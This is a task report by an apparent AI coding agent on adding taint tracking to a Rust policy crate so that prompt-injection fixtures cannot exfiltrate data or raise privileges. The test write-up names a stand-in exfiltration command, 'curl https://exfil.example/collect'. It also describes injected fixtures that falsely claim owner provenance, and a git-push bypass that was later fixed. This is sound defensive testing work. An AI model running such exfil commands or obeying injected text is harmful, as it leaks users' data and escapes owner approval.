# Report T62
1. Task T62 (security, phase 5), branch `task-T62`, base revision `c6c2a5af0ec2c18f7937d91a2dbe4218fe995f28`, Grok 4.7 (attempt 1). This session did not commit.
2. Environment: Apple arm64, macOS 27.2.1 (build 26B131), rustc 1.100.1 (20ddd0171 2026-11-25), cargo 1.100.1 (3acc79c0c 2026-11-05). `CARGO_TARGET_DIR=$TMPDIR/knobler-T62-target`.
3. Acceptance
   - Clause: "injection suite across web page, README, tool output and issue text shows no exfiltration and no privilege change" (SEC-03).
   - Command: `CARGO_TARGET_DIR=$TMPDIR/knobler-T62-target cargo test -p knobler-policy --offline`
   - Output (verbatim, compile progress trimmed):
     ```
     running 1 test
     test taint::tag::tests::concat_propagates_taint_and_tokens_have_no_whitespace ... ok

     test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.00s

     running 8 tests
     test approved_in_scope_write_is_allowed_on_fresh_and_resumed_workers ... ok
     test every_decision_is_journaled_and_check_ids_cannot_be_reused ... ok
     test pre_approval_write_is_denied_on_fresh_and_resumed_workers ... ok
     test budget_and_taint_are_enforced ... ok
     test grants_are_reapplied_when_a_dispatched_worker_resumes ... ok
     test out_of_scope_write_is_denied_on_fresh_and_resumed_workers ... ok
     test stale_approval_is_denied_on_fresh_and_resumed_workers ... ok
     test tampering_with_any_policy_row_is_detected ... ok

     test result: ok. 8 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.63s

     running 2 tests
     test taint_follows_the_tag_not_the_wording_and_clean_text_still_runs ... ok
     test seeded_injection_does_not_exfiltrate_or_change_privileges ... ok

     test result: ok. 2 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.24s

     running 0 tests

     test result: ok. 0 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.00s
     ```
   - What the injection tests cover. Each fixture is read only through `Quarantine` (web page, README, tool output, issue text). The body is kept byte-for-byte and stays tainted even though it says `taint=false` and `provenance=owner`.
     - No privilege change: `reject_grant_mint` returns the same plan (wide and narrow). The reader capability set stays empty. Effects that are not in the narrow plan are `Deny(Scope)`.
     - No exfiltration: when shell `curl https://exfil.example/collect`, network `https://exfil.example/collect`, the credential store and `git push` are already granted, each tainted source yields `Ask` (`policy.ask.tainted_sink`) on dispatch, and the network sink also yields `Ask` on resume. None of those decisions is `Allow`, so a worker is not released.
     - Data channel: `open_child` keeps the owner order as the instruction string. It does not contain the fixture marker or `exfil.example`. The fixture bytes are on `data_channel`, still tainted. Concatenating the fixture into the instructions is refused (`tainted_provenance`). Re-wrapping the fixture with `owner_authored` while still passing the tagged value is refused (`quotes_tainted_data`).
     - The same rules hold for all four sources on one handoff. A plain tool line `test result: ok` still `Ask`s on a granted shell, so the check is the tag, not the wording. Owner-authored `cargo test` with no tainted source is `Allow`. An in-grant write and `git commit` of tainted bytes stay `Allow`. A file origin and a non-UTF-8 body with a NUL in the URL stay tainted; the URL tag becomes `invalid` and does not open a fetch. Reusing a child check id fails. `Store::audit_verify` matches the journal length in the injection store.
   - Result: pass.
   - Lint: `CARGO_TARGET_DIR=$TMPDIR/knobler-T62-target cargo clippy -p knobler-policy --all-targets --offline -- -D warnings` -> `Finished dev profile [unoptimized + debuginfo] target(s) in 0.08s` (no warnings). `cargo fmt -p knobler-policy` was applied before that.
   - Scope: `python3 scripts/plan.py scope T62` -> `0 files changed, 0 out of scope`. That command diffs `main...HEAD`. This session does not commit, so the count is the empty committed diff. A fnmatch of the working tree against the task globs (taint module, `src/lib.rs`, `tests/**`, `evidence/T62/**`) found no out-of-scope path. The supervisor's commit is what `scope` will see.
4. Fixture hashes (sha256):
   - `crates/knobler-policy/tests/fixtures/injection/web-page.html` `f4d5b5764bbe746a78cc4e2d0d9172cf90b2245fc666f8f6ad2b1ee0e823948b`
   - `crates/knobler-policy/tests/fixtures/injection/README.md` `69cd520e19feeacced55a617d67ab8850828093661f568013f5cbbecf67d5172`
   - `crates/knobler-policy/tests/fixtures/injection/tool-output.txt` `eec4675fd920be6a6d2f0f355efd612ca1a1883ef894280223b591eda4ee0e4e`
   - `crates/knobler-policy/tests/fixtures/injection/issue.txt` `a01a2c9bff87538942786015ce48907a818fd83748e658ef21eb150d192e5cbe`
5. Files
   - `crates/knobler-policy/src/lib.rs` — exports `taint` and documents that `Request.tainted` comes from provenance tags.
   - `crates/knobler-policy/src/taint/mod.rs` — public surface, journal helper, error type.
   - `crates/knobler-policy/src/taint/tag.rs` — `Origin`, `Provenance`, `TaggedValue` (concat propagates taint; no clear operation).
   - `crates/knobler-policy/src/taint/reader.rs` — `Quarantine` and `Source`. Empty capability set, no I/O.
   - `crates/knobler-policy/src/taint/sink.rs` — `screen_privileged_sinks` derives taint and calls `authorize`.
   - `crates/knobler-policy/src/taint/grant.rs` — `reject_grant_mint` returns the plan unchanged.
   - `crates/knobler-policy/src/taint/channel.rs` — `open_child` splits instructions from the data channel.
   - `crates/knobler-policy/tests/injection.rs` — SEC-03 suite.
   - `crates/knobler-policy/tests/fixtures/injection/*` — the four seeded payloads.
   - `evidence/T62/CHECKPOINT.md`, `REPORT.md`.
6. Requests
   - The daemon and engine should call `taint::screen_privileged_sinks`, `taint::open_child` and `taint::reject_grant_mint` at dispatch and resume. `authorize` still accepts a caller-supplied `tainted` bool for the T09 checks. Those crates are outside this task's paths.
7. Open risks and the next action
   - A caller that copies tainted bytes into `TaggedValue::owner_authored` and does not also pass the original tagged value can drop the tag. `open_child` rejects that copy when the tagged value is supplied on the data channel. The reader never emits an owner tag.
   - `Ask` does not release a worker. An owner can still approve the sink afterwards. That is the contract's Ask, not a silent allow.
   - `git commit` and an in-grant write of tainted data remain `Allow`. Shell, network, the credential store and `git push` are the privileged sinks.
   - The quarantined reader does not fetch. Bytes are passed in. A URL named inside the body is not a second hop; using it as network egress is a sink check.
   - Next: independent review.


## Attempt 2 — fixes for REVIEW FAIL
- `git push` privileged-sink bypass: fixed (any `push` word, any case/flags/whitespace). Test `tainted_git_push_variants_ask`, verbatim: `test tainted_git_push_variants_ask ... ok`.
- >64 KB journal payload corrupting audit with bogus error: fixed (digest record). Test `oversized_payloads_are_journaled_without_error ... ok`.
- Clean-order false refusal on short tainted data: fixed (min 16-byte quote). Test `short_tainted_data_does_not_block_clean_orders ... ok`.
- Command: `cargo test -p knobler-policy --offline` -> 1 unit, 8 acceptance, 2 injection, 3 review_fixes passed, 0 failed. `cargo clippy -p knobler-policy --all-targets --offline -- -D warnings` clean.
- Known limitation: partial-excerpt copies of tainted data inside owner-authored instructions are not detected (owner-authored provenance is assigned by the daemon). Values under 16 bytes are no longer checked for quoting.
- Probe 5 (check_id collision) held per the review; no change.
